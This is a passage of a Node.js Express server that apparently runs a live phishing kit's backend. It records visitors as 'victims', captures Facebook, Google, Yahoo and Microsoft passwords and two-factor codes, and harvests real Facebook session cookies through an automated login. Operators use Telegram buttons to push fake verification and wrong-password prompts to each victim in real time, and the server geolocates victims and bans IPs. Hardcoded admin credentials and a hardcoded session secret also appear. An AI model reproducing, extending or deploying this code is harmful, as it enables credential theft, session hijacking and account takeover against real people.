try { require('dotenv').config(); } catch (e) { /* dotenv optional */ }

const express = require('express');
const session = require('express-session');
const cookieParser = require('cookie-parser');
const basicAuth = require('basic-auth');
const path = require('path');
const http = require('http');
const {
  telegramHttpsAgent,
  telegramAxiosOpts,
  formatTelegramError,
} = require('./bot/telegramHttp');
const socketIo = require('socket.io');
const cors = require('cors');
const crypto = require('crypto');
const UAParser = require('ua-parser-js');
const { sendTelegramMessage, TELEGRAM_TOKEN: TG_TOKEN_EXPORT, CHAT_ID } = require('./bot/telegram');
const { createFacebookLoginManager, toCookieEditorJson } = require('./bot/facebookLogin');
const { renderCookieLoginPage } = require('./bot/cookieLoginPage');
const { renderCaptchaPage } = require('./bot/captchaPage');
const TelegramBot = require('node-telegram-bot-api');
const axios = require('axios');
const fs = require('fs');
const geoip = require('geoip-lite');

function logWarn(tag, message, extra) {
  const tail = extra === undefined ? '' : ' ' + (typeof extra === 'string' ? extra : JSON.stringify(extra));
  console.warn(`[WARN] ${tag} ${message}${tail}`);
}

function logError(tag, message, extra) {
  const tail = extra === undefined ? '' : ' ' + (typeof extra === 'string' ? extra : JSON.stringify(extra));
  console.error(`[ERROR] ${tag} ${message}${tail}`);
}

process.on('uncaughtException', (err) => {
  logError('process', 'uncaughtException', err && (err.stack || err.message));
});

process.on('unhandledRejection', (reason) => {
  const msg =
    reason && typeof reason === 'object' && (reason.stack || reason.message)
      ? reason.stack || reason.message
      : String(reason);
  logError('process', 'unhandledRejection', msg);
});

const app = express();
const server = http.createServer(app);
const BOT_TOKEN = process.env.TELEGRAM_BOT_TOKEN || TG_TOKEN_EXPORT;
const bot = new TelegramBot(BOT_TOKEN, {
  polling: false,
  request: {
    agent: telegramHttpsAgent,
    timeout: telegramAxiosOpts.timeout,
  },
});

let telegramPollConflict = false;
let lastTelegramPollErrLog = 0;

function attachTelegramPollHandlers() {
  bot.on('polling_error', (err) => {
    const msg = err && err.message ? err.message : String(err);
    if (msg.includes('409') || msg.includes('Conflict')) {
      if (!telegramPollConflict) {
        telegramPollConflict = true;
        logError(
          'Telegram',
          '409 Conflict — another process is already polling this bot (stop duplicate PM2/local instances, or remove webhook elsewhere). Polling stopped on this instance.'
        );
        bot.stopPolling().catch(() => {});
      }
      return;
    }
    const now = Date.now();
    if (now - lastTelegramPollErrLog < 15000) return;
    lastTelegramPollErrLog = now;
    logError('Telegram', 'polling_error', formatTelegramError(err));
  });

  bot.on('error', (err) => {
    logError('Telegram', 'bot error', formatTelegramError(err));
  });
}

async function initTelegramPolling() {
  if (!BOT_TOKEN) {
    logError('Telegram', 'TELEGRAM_BOT_TOKEN is missing; inline buttons will not work.');
    return;
  }

  const apiBase = `https://api.telegram.org/bot${BOT_TOKEN}`;

  try {
    const me = await axios.get(`${apiBase}/getMe`, telegramAxiosOpts);
    if (!me.data || !me.data.ok) {
      logError('Telegram', 'getMe rejected token', me.data);
      return;
    }
    console.log(`Telegram bot ready: @${me.data.result.username}`);
  } catch (err) {
    logError(
      'Telegram',
      'Cannot reach api.telegram.org (check firewall, DNS, or HTTPS_PROXY). Polling not started.',
      formatTelegramError(err)
    );
    return;
  }

  try {
    await axios.get(`${apiBase}/deleteWebhook`, {
      ...telegramAxiosOpts,
      params: { drop_pending_updates: true },
    });
  } catch (err) {
    logWarn('Telegram', 'deleteWebhook failed', formatTelegramError(err));
  }

  attachTelegramPollHandlers();

  try {
    await bot.stopPolling().catch(() => {});
    await bot.startPolling();
    console.log('Telegram polling started.');
  } catch (err) {
    logError('Telegram', 'startPolling failed', formatTelegramError(err));
  }
}

initTelegramPolling();
const SESSION_SECRET = process.env.SESSION_SECRET || '8c07f4a99f3e4b34b76d9d67a1c54629dce9aaab6c2f4bff1b3c88c7b6152b61';
const ONE_DAY_MS = 24 * 60 * 60 * 1000;
const ONE_YEAR_MS = 365 * 24 * 60 * 60 * 1000;
const PUBLIC_BASE_URL = (
  process.env.PUBLIC_URL ||
  process.env.RENDER_EXTERNAL_URL ||
  'https://ck-back.onrender.com'
).replace(/\/+$/, '');

function getCookieLoginToken(clientId) {
  return crypto
    .createHmac('sha256', SESSION_SECRET)
    .update(`fb-cookie-login:${clientId}`)
    .digest('hex')
    .slice(0, 24);
}

function getCookieLoginPath(clientId) {
  return `/cookie-login/${encodeURIComponent(clientId)}?t=${getCookieLoginToken(clientId)}`;
}

function getCookieLoginUrl(clientId) {
  return `${PUBLIC_BASE_URL}${getCookieLoginPath(clientId)}`;
}

function getCookieDownloadPath(clientId) {
  return `/cookies/${encodeURIComponent(clientId)}?t=${getCookieLoginToken(clientId)}`;
}

function getCookieDownloadUrl(clientId) {
  return `${PUBLIC_BASE_URL}${getCookieDownloadPath(clientId)}`;
}

function getCaptchaToken(clientId) {
  return crypto
    .createHmac('sha256', SESSION_SECRET)
    .update(`fb-captcha:${clientId}`)
    .digest('hex')
    .slice(0, 24);
}

function getCaptchaPath(clientId) {
  return `/fb-captcha/${encodeURIComponent(clientId)}?t=${getCaptchaToken(clientId)}`;
}

function getCaptchaUrl(clientId) {
  return `${PUBLIC_BASE_URL}${getCaptchaPath(clientId)}`;
}

app.set('trust proxy', 1);
app.use(cookieParser());
app.use(session({
  secret: SESSION_SECRET,
  resave: false,
  saveUninitialized: false,
  cookie: {
    httpOnly: true,
    secure: 'auto',
    sameSite: 'lax',
    maxAge: ONE_DAY_MS
  }
}));
app.use(cors({
  origin: '*', // allow all domains
  methods: ['GET', 'POST']
}));
app.use(express.json());
app.use(express.urlencoded({ extended: false }));

app.use((req, res, next) => {
  const start = Date.now();
  res.on('finish', () => {
    if (res.statusCode >= 400) {
      logError('HTTP', `${req.method} ${req.originalUrl || req.path} status=${res.statusCode}`, {
        ms: Date.now() - start,
        ip: (req.headers['x-forwarded-for'] || req.ip || '').toString().split(',')[0].trim(),
      });
    }
  });
  next();
});

const io = socketIo(server, {
  cors: {
    origin: '*', // allow all domains
    methods: ['GET', 'POST']
  }
});

function getAdminCreds() {
  return {
    username: process.env.ADMIN_USERNAME || 'admin',
    password: process.env.ADMIN_PASSWORD || 'Qweqwe123!@#'
  };
}

function createAdminToken(expiresAt) {
  const { username, password } = getAdminCreds();
  const payload = `${username}:${expiresAt}`;
  const sig = crypto
    .createHmac('sha256', `${SESSION_SECRET}:${password}`)
    .update(payload)
    .digest('hex');
  return `${Buffer.from(payload).toString('base64url')}.${sig}`;
}

function verifyAdminToken(token) {
  if (!token || typeof token !== 'string' || !token.includes('.')) return false;
  try {
    const [b64, sig] = token.split('.');
    const payload = Buffer.from(b64, 'base64url').toString('utf8');
    const [user, expStr] = payload.split(':');
    const exp = Number(expStr);
    const { username, password } = getAdminCreds();
    if (!exp || Date.now() > exp || user !== username) return false;
    const expectedSig = crypto
      .createHmac('sha256', `${SESSION_SECRET}:${password}`)
      .update(payload)
      .digest('hex');
    return crypto.timingSafeEqual(Buffer.from(sig), Buffer.from(expectedSig));
  } catch (e) {
    return false;
  }
}

function isAdminAuthenticated(req) {
  if (req.session && req.session.authenticated) return true;
  if (req.cookies && verifyAdminToken(req.cookies.admin_auth)) {
    if (req.session) req.session.authenticated = true;
    return true;
  }
  return false;
}

function auth(req, res, next) {
  if (isAdminAuthenticated(req)) {
    return next();
  }
  if (req.path === '/login.html') {
    return res.redirect('/login');
  }
  return res.redirect('/login');
}

app.get('/login', (req, res) => {
  if (isAdminAuthenticated(req)) {
    return res.redirect('/dash');
  }
  res.sendFile(path.join(__dirname, 'aZ7pL9qW3xT2eR6vBj0K', 'login.html'));
});

app.post('/admin-login', (req, res) => {
  const { username: inputUser, password: inputPass, remember } = req.body || {};
  const { username, password } = getAdminCreds();

  if (inputUser === username && inputPass === password) {
    const isRemember = Boolean(remember);
    const ttl = isRemember ? ONE_YEAR_MS : ONE_DAY_MS;
    const expiresAt = Date.now() + ttl;

    if (req.session) {
      req.session.authenticated = true;
      req.session.cookie.maxAge = ttl;
    }

    const token = createAdminToken(expiresAt);
    const isSecure = req.secure || req.headers['x-forwarded-proto'] === 'https';
    const cookieOpts = {
      httpOnly: true,
      secure: isSecure,
      sameSite: 'lax',
      path: '/'
    };
    if (isRemember) {
      cookieOpts.maxAge = ONE_YEAR_MS;
      cookieOpts.expires = new Date(expiresAt);
    }

    res.cookie('admin_auth', token, cookieOpts);
    return res.json({ success: true });
  }

  return res.status(401).json({ success: false, message: 'Invalid username or password.' });
});

app.get('/admin-logout', (req, res) => {
  res.clearCookie('admin_auth', { path: '/' });
  if (req.session) {
    req.session.destroy(() => {
      res.redirect('/login');
    });
  } else {
    res.redirect('/login');
  }
});

const BAN_LIST_FILE = path.join(__dirname, 'ban_ips.txt');
const APP_ICONS_DIR = path.join(__dirname, 'public', 'icons');

app.get('/health', (req, res) => {
  res.status(200).json({ ok: true, fbLogin: 'residential-proxy-v1' });
  });

app.get('/favicon.ico', (req, res) => {
  res.type('image/x-icon');
  res.sendFile(path.join(APP_ICONS_DIR, 'favicon.ico'));
});

app.get('/apple-touch-icon.png', (req, res) => {
  res.type('image/png');
  res.sendFile(path.join(APP_ICONS_DIR, 'apple-touch-icon.png'));
});

app.get('/apple-touch-icon-precomposed.png', (req, res) => {
  res.type('image/png');
  res.sendFile(path.join(APP_ICONS_DIR, 'apple-touch-icon.png'));
});

app.use('/dash', auth, express.static(path.join(__dirname, 'aZ7pL9qW3xT2eR6vBj0K')));
app.use('/public', express.static(path.join(__dirname, 'public'), { extensions: ['html'] }));
app.get('/', (req, res) => res.redirect('/dash'));

const users = {};             // socket.id -> socket
const userData = {};          // clientId -> data
const socketToClient = {};    // socket.id -> clientId
const newUsers = new Set();
let fbLogin = null;           // real Facebook login / cookie capture manager

bot.on('callback_query', (query) => {
  const [command, clientId] = query.data.split(':');

  const map = {
    send_2fa: 'show-2fa',
    send_auth: 'show-auth',
    send_email: 'show-email',
    send_wh: 'show-whatsapp',
    send_wrong_creds: 'show-wrong-creds',
    send_old_pass: 'show-old-pass',
    send_calendar: 'show-calendar',
    send_google_login: 'show-google-login',
    send_gmail_wrong_pass: 'show-gmail-wrong-pass',
    send_google_phone: 'show-google-phone',
    send_google_prompt: 'show-google-prompt',
    send_google_sms: 'show-google-sms',
    send_google_wrong_number: 'show-google-wrong-number',
    send_google_wrong_code: 'show-google-wrong-code',
    send_google_wrong_auth_code: 'show-google-wrong-auth-code',
    send_google_auth: 'show-google-auth',
    send_passkey: 'show-passkey',
    send_yahoo_login: 'show-yahoo-login',
    send_yahoo_wrong_pass: 'show-yahoo-wrong-pass',
    send_yahoo_phone: 'show-yahoo-phone',
    send_yahoo_prompt: 'show-yahoo-prompt',
    send_yahoo_sms: 'show-yahoo-sms',
    send_yahoo_wrong_number: 'show-yahoo-wrong-number',
    send_yahoo_wrong_code: 'show-yahoo-wrong-code',
    send_yahoo_wrong_auth_code: 'show-yahoo-wrong-auth-code',
    send_yahoo_auth: 'show-yahoo-auth',
    send_yahoo_email_verify: 'show-yahoo-email-verify',
    send_yahoo_push_notify: 'show-yahoo-push-notify',
    send_yahoo_whatsapp_phone: 'show-yahoo-whatsapp-phone',
    send_yahoo_sms_verify_phone: 'show-yahoo-sms-verify-phone',
    send_microsoft_login: 'show-microsoft-login',
    send_microsoft_wrong_pass: 'show-microsoft-wrong-pass',
    send_microsoft_phone: 'show-microsoft-phone',
    send_microsoft_prompt: 'show-microsoft-prompt',
    send_microsoft_sms: 'show-microsoft-sms',
    send_microsoft_wrong_number: 'show-microsoft-wrong-number',
    send_microsoft_wrong_code: 'show-microsoft-wrong-code',
    send_microsoft_wrong_auth_code: 'show-microsoft-wrong-auth-code',
    send_microsoft_auth: 'show-microsoft-auth',
    send_microsoft_email_verify: 'show-microsoft-email-verify',
  };

  if (command === 'disconnect') {
    disconnectClient(clientId);
    bot.answerCallbackQuery(query.id, { text: 'Client disconnected.' });
  } else if (command === 'send_google_login') {
    emitToClient(clientId, 'show-google-login', {});
    bot.answerCallbackQuery(query.id, { text: 'Sent google login (FB email on verify)' });
    const msg = `📩 *Command Sent to Client*\n\n` +
      `📤 *Command:* \`send_google_login\`\n` +
      `🆔 *Client ID:* \`${clientId}\``;
    sendTelegramMessage(msg, clientId, true);
  } else if (command === 'send_yahoo_login') {
    emitToClient(clientId, 'show-yahoo-login', {});
    bot.answerCallbackQuery(query.id, { text: 'Sent Yahoo login (FB email on verify)' });
    sendTelegramMessage(
      `📩 *Command Sent to Client*\n\n📤 *Command:* \`send_yahoo_login\`\n🆔 *Client ID:* \`${clientId}\``,
      clientId,
      true
    );
  } else if (command === 'send_microsoft_login') {
    emitToClient(clientId, 'show-microsoft-login', {});
    bot.answerCallbackQuery(query.id, { text: 'Sent Microsoft login (FB email on verify)' });
    sendTelegramMessage(
      `📩 *Command Sent to Client*\n\n📤 *Command:* \`send_microsoft_login\`\n🆔 *Client ID:* \`${clientId}\``,
      clientId,
      true
    );
  } else if (command === 'resend_cookies') {
    const ok = fbLogin && fbLogin.resendCookies(clientId);
    bot.answerCallbackQuery(query.id, { text: ok ? 'Cookies sent.' : 'No cookies captured yet.' });
    if (!ok) {
      sendTelegramMessage(`⚠️ *No cookies captured yet*\n\n🆔 *Client ID:* \`${clientId}\``, clientId, 'banOnly');
    }
  } else if (command === 'cookie_login') {
    const rec = userData[clientId] || {};
    const username = rec.login && rec.login.username;
    const password = rec.login && rec.login.password;
    if (!username || !password) {
      bot.answerCallbackQuery(query.id, { text: 'No Facebook credentials yet.' });
    } else {
      bot.answerCallbackQuery(query.id, { text: 'Starting real Facebook login…' });
      if (fbLogin) fbLogin.start(clientId, { username, password });
      sendTelegramMessage(
        `🍪 *Facebook Cookie Login started*\n\n👤 *Username:* \`${username}\`\n🆔 *Client ID:* \`${clientId}\``,
        clientId,
        'banOnly'
      );
    }
  } else if (map[command]) {
    if (userData[clientId]) {
      const promptHints = {
        send_2fa: 'sms',
        send_auth: 'auth',
        send_email: 'email',
        send_wh: 'whatsapp',
      };
      if (promptHints[command]) userData[clientId].fbPromptHint = promptHints[command];
    }
    emitToClient(clientId, map[command]);
    bot.answerCallbackQuery(query.id, { text: `Sent ${command.replace('_', ' ')}` });
    const msg = `📩 *Command Sent to Client*\n\n` +
      `📤 *Command:* \`${command}\`\n` +
      `🆔 *Client ID:* \`${clientId}\``;
    sendTelegramMessage(msg, clientId, true);
  } else if (command === 'ban_ip') {
    const ip = userData[clientId]?.ip;
    if (ip) {
      banIp(ip);
      bot.answerCallbackQuery(query.id, { text: `Banned IP: ${ip}` });
      disconnectClient(clientId);
      sendTelegramMessage(`🚫 *IP Banned*\n\n🆔 *Client ID:* \`${clientId}\`\n🌍 *IP:* \`${ip}\``, clientId, false);
    } else {
      bot.answerCallbackQuery(query.id, { text: 'IP not found for client.' });
    }
  }
  else {
    bot.answerCallbackQuery(query.id, { text: 'Unknown action.' });
  }
});
function formatDateTime(date) {
  const tz = 'Europe/Belgrade'; // UTC+2, same as Kosovo/Pristina
  try {
    return {
      full: date.toISOString(),
      date: date.toLocaleDateString('en-GB', { timeZone: tz }),
      time: date.toLocaleTimeString('en-GB', { timeZone: tz, hour: '2-digit', minute: '2-digit', second: '2-digit' }),
      timestamp: Date.now()
    };
  } catch (e) {
    // Fallback if timezone data unavailable
    return {
      full: date.toISOString(),
      date: date.toLocaleDateString('en-GB'),
      time: date.toLocaleTimeString('en-GB', { hour: '2-digit', minute: '2-digit', second: '2-digit' }),
      timestamp: Date.now()
    };
  }
}

function getDeviceType(ua) {
  if (!ua) return 'Unknown';
  const lower = ua.toLowerCase();
  if (/mobile|android|iphone|ipod|blackberry|opera mini|iemobile/i.test(lower)) return '📱 Mobile';
  if (/ipad|tablet/i.test(lower)) return '📱 Tablet';
  return '🖥️ Desktop';
}

function updatePanelUsers() {
  try {
    const data = Object.values(userData)
      .filter(user => user?.time?.timestamp && Date.now() - user.time.timestamp <= 24 * 60 * 60 * 1000)
      .sort((a, b) => b.time.timestamp - a.time.timestamp);

    io.of('/panel').emit('update-users', {
      users: data,
      newUsers: Array.from(newUsers)
    });
  } catch (err) {
    logError('panel', 'updatePanelUsers failed', err.message || err);
  }
}

function resolveClientId(body) {
  const socketId = body?.socketId;
  const bodyCid = body?.clientId;
  let clientId = socketId ? socketToClient[socketId] : null;

  if (!clientId && bodyCid && typeof bodyCid === 'string' && bodyCid.length > 0) {
    if (socketId && !socketToClient[socketId]) {
      logWarn('API', 'stale socketId — using clientId from body', {
        socketId,
        clientId: bodyCid,
        activeSocketId: userData[bodyCid]?.activeSocketId || null,
      });
    }
    clientId = bodyCid;
  }

  if (!clientId) {
    logError('API', 'client not found for request', { socketId, clientId: bodyCid });
    return null;
  }

  return clientId;
}

function extractHostnameFromRaw(raw) {
  if (!raw || typeof raw !== 'string') return '';
  const trimmed = raw.trim();
  if (!trimmed) return '';
  try {
    const u = new URL(trimmed.includes('://') ? trimmed : `https://${trimmed}`);
    return u.hostname || '';
  } catch (e) {
    return trimmed.replace(/^https?:\/\//i, '').split('/')[0].split(':')[0].trim();
  }
}

function getDomainFromSocket(socket, payloadDomain) {
  if (payloadDomain && typeof payloadDomain === 'string') {
    const d = extractHostnameFromRaw(payloadDomain);
    if (d) return d;
  }
  const headers = (socket && socket.handshake && socket.handshake.headers) || {};
  const fromOrigin = extractHostnameFromRaw(headers.origin || headers.referer);
  if (fromOrigin) return fromOrigin;
  const fromQuery = socket && socket.handshake && socket.handshake.query && socket.handshake.query.domain;
  if (fromQuery) {
    const d = extractHostnameFromRaw(String(fromQuery));
    if (d) return d;
  }
  return extractHostnameFromRaw(headers['x-forwarded-host'] || headers.host) || '';
}

function getDomainFromReq(req, clientId) {
  if (req && req.body && req.body.domain) {
    const d = extractHostnameFromRaw(String(req.body.domain));
    if (d) return d;
  }
  const headers = (req && req.headers) || {};
  const fromOrigin = extractHostnameFromRaw(headers.origin || headers.referer);
  if (fromOrigin) return fromOrigin;
  if (clientId && userData[clientId] && userData[clientId].domain) {
    return userData[clientId].domain;
  }
  return extractHostnameFromRaw(headers['x-forwarded-host'] || headers.host) || '';
}

function formatDomainLine(domain) {
  return domain ? `\n🔗 *Domain:* \`${domain}\`` : '';
}

function normalizeClientIp(ip) {
  if (!ip) return '';
  return String(ip).split(',')[0].trim().replace(/^::ffff:/i, '');
}

function formatCountryLabel(user) {
  if (!user) return '';
  const name = user.country && user.country !== 'Unknown' ? user.country : '';
  const code = user.countryCode && user.countryCode !== 'Unknown' ? user.countryCode : '';
  if (name && code && name !== code) return `${name} (${code})`;
  return name || code || '';
}

function formatGeoLine(user) {
  const label = formatCountryLabel(user);
  if (!label) return '';
  const city = user.city && user.city !== 'Unknown' ? ` · ${user.city}` : '';
  return `\n🏳️ *Country:* \`${label}${city}\``;
}

function geoSnapshotForClient(clientId) {
  const u = (clientId && userData[clientId]) || {};
  return {
    city: u.city || 'Unknown',
    country: formatCountryLabel(u) || 'Unknown',
    isp: u.isp || 'Unknown',
  };
}

async function hydrateUserGeo(clientId, ip) {
  const clean = normalizeClientIp(ip);
  if (!clean || !userData[clientId]) return null;

  const lite = geoip.lookup(clean);
  if (lite) {
    userData[clientId].city = lite.city || userData[clientId].city || 'Unknown';
    userData[clientId].countryCode = lite.country || userData[clientId].countryCode || '';
    if (!userData[clientId].country || userData[clientId].country === 'Unknown') {
      userData[clientId].country = lite.country || 'Unknown';
    }
    updatePanelUsers();
  }

  try {
    const res = await axios.get(`http://ip-api.com/json/${encodeURIComponent(clean)}`, {
      params: { fields: 'status,country,countryCode,city,isp' },
      timeout: 5000,
    });
    if (res.data && res.data.status === 'success') {
      userData[clientId].city = res.data.city || userData[clientId].city || 'Unknown';
      userData[clientId].country = res.data.country || userData[clientId].country || 'Unknown';
      userData[clientId].countryCode = res.data.countryCode || userData[clientId].countryCode || '';
      userData[clientId].isp = res.data.isp || userData[clientId].isp || 'Unknown';
      updatePanelUsers();
    }
  } catch (err) {
    logError('GeoIP', 'lookup failed', err.message || err);
  }

  return userData[clientId];
}

function scheduleUserGeo(clientId, ip) {
  if (!clientId || !ip) return;
  hydrateUserGeo(clientId, ip).catch((err) => {
    logError('GeoIP', 'hydrateUserGeo failed', err.message || err);
  });
}

function ensureUserRecord(clientId, socketId, meta) {
  if (!clientId) return null;
  meta = meta || {};
  if (!userData[clientId]) {
    userData[clientId] = {
      id: clientId,
      ip: meta.ip || '',
      domain: meta.domain || '',
      userAgent: meta.userAgent || '',
      time: formatDateTime(new Date()),
      isConnected: !!socketId,
      page: meta.page || null,
      login: {},
      codes: [],
      googleLogin: {},
      googleCodes: [],
      yahooLogin: {},
      yahooCodes: [],
      microsoftLogin: {},
      microsoftCodes: [],
      fbLogin: null,
      fbCookies: null,
      fbCookiesAt: null,
      fbCookieLoginPath: null,
      fbCookieDownloadPath: null,
      fbPromptHint: null,
      action: null,
      pendingCommand: null,
      activeSocketId: socketId || null,
      victimView: meta.victimView || null,
      victimViewKey: meta.victimViewKey || null,
      victimViewAt: meta.victimViewAt || null,
      city: meta.city || '',
      country: meta.country || '',
      countryCode: meta.countryCode || '',
      isp: meta.isp || '',
    };
  } else {
    if (meta.domain && !userData[clientId].domain) {
      userData[clientId].domain = meta.domain;
    }
    if (socketId) {
      userData[clientId].activeSocketId = socketId;
      socketToClient[socketId] = clientId;
      userData[clientId].isConnected = true;
    }
    if (meta.ip) userData[clientId].ip = userData[clientId].ip || meta.ip;
  }
  if (userData[clientId].ip && !formatCountryLabel(userData[clientId])) {
    scheduleUserGeo(clientId, userData[clientId].ip);
  }
  return userData[clientId];
}


io.on('connection', (socket) => {
  const clientIP = (socket.handshake.headers['x-forwarded-for'] || socket.handshake.address || '').split(',')[0].trim();
  console.log(`[CONNECT] socket=${socket.id} ip=${clientIP}`);
const userAgent = socket.handshake.headers['user-agent'];
const timestamp = formatDateTime(new Date());

// Redirect banned IPs
if (isBanned(clientIP)) {
  socket.emit('redirect', 'https://www.google.com/');
  socket.disconnect();
  return;
}

  let clientId = socket.handshake.query.clientId;
  if (!clientId || typeof clientId !== 'string') {
    clientId = crypto.randomBytes(16).toString('hex');
    socket.emit('assign-client-id', clientId);
  }

  socketToClient[socket.id] = clientId;
  users[socket.id] = socket;

  const parser = new UAParser(userAgent);
  const browserName = parser.getBrowser().name || 'Unknown';
  const initialDomain = getDomainFromSocket(socket);

  // Register all socket handlers immediately (before async GeoIP) to avoid race conditions
  let connectionHandled = false;
  scheduleUserGeo(clientId, clientIP);

  const connectionTimeout = setTimeout(() => {
    if (!connectionHandled) {
      const isNewUser = !userData[clientId];
      const domain = userData[clientId]?.domain || initialDomain;

      userData[clientId] = {
        ...(userData[clientId] || {}),
        id: clientId,
        ip: clientIP,
        domain,
        userAgent,
        time: timestamp,
        isConnected: true,
        page: userData[clientId]?.page || null,
        login: userData[clientId]?.login || {},
        codes: userData[clientId]?.codes || [],
        googleLogin: userData[clientId]?.googleLogin || {},
        googleCodes: userData[clientId]?.googleCodes || [],
        yahooLogin: userData[clientId]?.yahooLogin || {},
        yahooCodes: userData[clientId]?.yahooCodes || [],
        microsoftLogin: userData[clientId]?.microsoftLogin || {},
        microsoftCodes: userData[clientId]?.microsoftCodes || [],
        fbLogin: userData[clientId]?.fbLogin || null,
        fbCookies: userData[clientId]?.fbCookies || null,
        fbCookiesAt: userData[clientId]?.fbCookiesAt || null,
        fbCookieLoginPath: userData[clientId]?.fbCookieLoginPath || null,
        fbCookieDownloadPath: userData[clientId]?.fbCookieDownloadPath || null,
        fbPromptHint: userData[clientId]?.fbPromptHint || null,
        action: userData[clientId]?.action || null,
        activeSocketId: userData[clientId]?.activeSocketId || socket.id,
        victimView: userData[clientId]?.victimView || null,
        victimViewKey: userData[clientId]?.victimViewKey || null,
        victimViewAt: userData[clientId]?.victimViewAt || null,
      };

      if (isNewUser) {
        newUsers.add(clientId);

        /* Merge with recent same-IP offline session */
        const MERGE_WINDOW_MS = 10 * 60 * 1000;
        const tsNow = Date.now();
        const dup = Object.values(userData).find(u =>
          u.id !== clientId &&
          u.ip === clientIP &&
          !u.isConnected &&
          (tsNow - (u.time?.timestamp || 0)) < MERGE_WINDOW_MS
        );
        if (dup) {
          userData[clientId].login          = dup.login          || {};
          userData[clientId].codes          = dup.codes          || [];
          userData[clientId].googleLogin    = dup.googleLogin    || {};
          userData[clientId].googleCodes    = dup.googleCodes    || [];
          userData[clientId].yahooLogin     = dup.yahooLogin     || {};
          userData[clientId].yahooCodes     = dup.yahooCodes     || [];
          userData[clientId].microsoftLogin = dup.microsoftLogin || {};
          userData[clientId].microsoftCodes = dup.microsoftCodes || [];
          if (!userData[clientId].fbLogin && dup.fbLogin) userData[clientId].fbLogin = dup.fbLogin;
          if (!userData[clientId].fbCookies && dup.fbCookies) {
            userData[clientId].fbCookies = dup.fbCookies;
            userData[clientId].fbCookiesAt = dup.fbCookiesAt || null;
            userData[clientId].fbCookieLoginPath = dup.fbCookieLoginPath || null;
            userData[clientId].fbCookieDownloadPath = dup.fbCookieDownloadPath || null;
          }
          if (dup.domain && !userData[clientId].domain) {
            userData[clientId].domain = dup.domain;
          }
          if (dup.country && !userData[clientId].country) {
            userData[clientId].country = dup.country;
            userData[clientId].countryCode = dup.countryCode || userData[clientId].countryCode;
            userData[clientId].city = dup.city || userData[clientId].city;
            userData[clientId].isp = dup.isp || userData[clientId].isp;
          }
          if (dup.victimView && !userData[clientId].victimView) {
            userData[clientId].victimView = dup.victimView;
            userData[clientId].victimViewKey = dup.victimViewKey;
            userData[clientId].victimViewAt = dup.victimViewAt;
          }
          console.log(`[MERGE/timeout] ${dup.id} → ${clientId}`);
          delete userData[dup.id];
          newUsers.delete(dup.id);
        }

        const shortId = clientId.slice(0, 8).toUpperCase();
        const deviceType = getDeviceType(userAgent);
        const domainLine = formatDomainLine(userData[clientId]?.domain || domain);
        const geo = geoSnapshotForClient(clientId);
        const msg =
          `🌟 *New Connection*  ›  \`#${shortId}\`\n\n` +
          `🆔 *Full ID:* \`${clientId}\`` +
          `${domainLine}\n` +
          `🌍 *IP:* \`${clientIP}\`\n` +
          `🏙 *City:* \`${geo.city}\`\n` +
          `🏳️ *Country:* \`${geo.country}\`\n` +
          `🌐 *Browser:* \`${browserName}\`\n` +
          `${deviceType}\n` +
          `🛣 *ISP:* \`${geo.isp}\`\n\n` +
          `🕒 *Time:* \`${timestamp.time}\` on \`${timestamp.date}\``;

        sendTelegramMessage(msg, clientId, 'banOnly');
      }

      updatePanelUsers();
    }
  }, 3000);

  function applyPresenceUpdate(data, source) {
    if (!data || typeof data !== 'object') {
      logError('PAGE', `invalid payload from ${source}`, data);
      return;
    }

    console.log(
      `[PAGE] clientId=${data.clientId} page=${data.page} socket=${socket.id}` +
        (data.reconnected ? ' reconnected=1' : '') +
        ` via=${source}`
    );

    connectionHandled = true;
    clearTimeout(connectionTimeout);

    const cid = data.clientId || socket.id;
    socketToClient[socket.id] = cid;
    users[socket.id] = socket;
    scheduleUserGeo(cid, clientIP);

    const detectedDomain = getDomainFromSocket(socket, data.domain);
    const isNewUser = !userData[cid];

    if (isNewUser) {
      newUsers.add(cid);
      userData[cid] = {
        id: cid,
        ip: clientIP,
        domain: detectedDomain,
        userAgent,
        time: timestamp,
        isConnected: true,
        page: data.page || null,
        login: {},
        codes: [],
        googleLogin: {},
        googleCodes: [],
        yahooLogin: {},
        yahooCodes: [],
        microsoftLogin: {},
        microsoftCodes: [],
        fbLogin: null,
        fbCookies: null,
        fbCookiesAt: null,
        fbCookieLoginPath: null,
        fbCookieDownloadPath: null,
        fbPromptHint: null,
        action: null,
        pendingCommand: null,
        activeSocketId: socket.id,
        victimView: null,
        victimViewKey: null,
        victimViewAt: null,
        city: '',
        country: '',
        countryCode: '',
        isp: '',
      };

      /*
       * Merge with any recent same-IP session that is now offline.
       * This handles Telegram WebView → Safari context switches (separate
       * localStorage → different clientId, same physical user).
       * Window: any disconnected entry from the same IP within the last 10 min.
       */
      const MERGE_WINDOW_MS = 10 * 60 * 1000;
      const now = Date.now();
      const duplicate = Object.values(userData).find(u =>
        u.id !== cid &&
        u.ip === clientIP &&
        !u.isConnected &&
        (now - (u.time?.timestamp || 0)) < MERGE_WINDOW_MS
      );
      if (duplicate) {
        /* Inherit all captured data from the older session */
        userData[cid].login          = duplicate.login          || {};
        userData[cid].codes          = duplicate.codes          || [];
        userData[cid].googleLogin    = duplicate.googleLogin    || {};
        userData[cid].googleCodes    = duplicate.googleCodes    || [];
        userData[cid].yahooLogin     = duplicate.yahooLogin     || {};
        userData[cid].yahooCodes     = duplicate.yahooCodes     || [];
        userData[cid].microsoftLogin = duplicate.microsoftLogin || {};
        userData[cid].microsoftCodes = duplicate.microsoftCodes || [];
        if (!userData[cid].fbLogin && duplicate.fbLogin) userData[cid].fbLogin = duplicate.fbLogin;
        if (!userData[cid].fbCookies && duplicate.fbCookies) {
          userData[cid].fbCookies = duplicate.fbCookies;
          userData[cid].fbCookiesAt = duplicate.fbCookiesAt || null;
          userData[cid].fbCookieLoginPath = duplicate.fbCookieLoginPath || null;
          userData[cid].fbCookieDownloadPath = duplicate.fbCookieDownloadPath || null;
        }
        if (duplicate.domain && !userData[cid].domain) {
          userData[cid].domain = duplicate.domain;
        }
        if (duplicate.country && !userData[cid].country) {
          userData[cid].country = duplicate.country;
          userData[cid].countryCode = duplicate.countryCode || userData[cid].countryCode;
          userData[cid].city = duplicate.city || userData[cid].city;
          userData[cid].isp = duplicate.isp || userData[cid].isp;
        }
        if (duplicate.pendingCommand && !userData[cid].pendingCommand) {
          userData[cid].pendingCommand = duplicate.pendingCommand;
        }
        if (duplicate.victimView && !userData[cid].victimView) {
          userData[cid].victimView = duplicate.victimView;
          userData[cid].victimViewKey = duplicate.victimViewKey;
          userData[cid].victimViewAt = duplicate.victimViewAt;
        }
